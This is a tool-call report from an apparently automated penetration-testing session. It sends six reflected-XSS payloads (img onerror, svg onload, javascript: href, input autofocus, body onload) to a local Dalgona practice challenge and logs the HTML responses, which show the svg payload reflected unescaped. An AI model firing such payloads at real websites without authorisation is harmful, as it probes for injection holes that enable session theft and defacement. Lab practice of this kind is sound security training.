# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: probe_event_handlers_empty
- **Call ID**: 3Kl5N3XnigpVUvSytpgbjDQpdYC

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 3
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
packet: |
    GET {{PATH}} HTTP/1.1
    Host: 127.0.0.1:32831
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Accept: */*
paths: |-
    /page?name=
    /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E
    /page?name=%3Ca+href%3Djavascript%3Aalert%28%27XSS%27%29%3Eclick%3C%2Fa%3E
    /page?name=%3Cinput+onfocus%3Dalert%28%27XSS%27%29+autofocus%3E
    /page?name=%3Cbody+onload%3Dalert%28%27XSS%27%29%3E
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 3, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/6] /page?name= -> Status: 200, Size: 926 bytes
[info] [3/6] /page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 941 bytes
[info] [2/6] /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E -> Status: 200, Size: 926 bytes
[info] [4/6] /page?name=%3Ca+href%3Djavascript%3Aalert%28%27XSS%27%29%3Eclick%3C%2Fa%3E -> Status: 200, Size: 926 bytes
[info] [5/6] /page?name=%3Cinput+onfocus%3Dalert%28%27XSS%27%29+autofocus%3E -> Status: 200, Size: 926 bytes
[info] [6/6] /page?name=%3Cbody+onload%3Dalert%28%27XSS%27%29%3E -> Status: 500, Size: 290 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-752936765.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=
Status: 200
Size: 926 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 02:54:31 GMT
Content-Length: 926


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_triangle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 941 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 02:54:31 GMT
Content-Length: 941


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <svg onload=alert('XSS')>
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E
Status: 200
Size: 926 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 02:54:31 GMT
Content-Length: 926


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_triangle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%3Ca+href%3Djavascript%3Aalert%28%27XSS%27%29%3Eclick%3C%2Fa%3E
Status: 200
Size: 926 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 02:54:31 GMT
Content-Length: 926


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_triangle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%3Cinput+onfocus%3Dalert%28%27XSS%27%29+autofocus%3E
Status: 200
Size: 926 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 02:54:31 GMT
Content-Length: 926


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_triangle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>


--- Request #6 ---
Path: /page?name=%3Cbody+onload%3Dalert%28%27XSS%27%29%3E
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 02:54:31 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=                                        200      926       
[info] 3      /page?name=%3Csvg+onload%3Dalert%28%27XSS%27%...   200      941       
[info] 2      /page?name=%3Cimg+src%3Dx+onerror%3Dalert%28%...   200      926       
[info] 4      /page?name=%3Ca+href%3Djavascript%3Aalert%28%...   200      926       
[info] 5      /page?name=%3Cinput+onfocus%3Dalert%28%27XSS%...   200      926       
[info] 6      /page?name=%3Cbody+onload%3Dalert%28%27XSS%27...   500      290       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
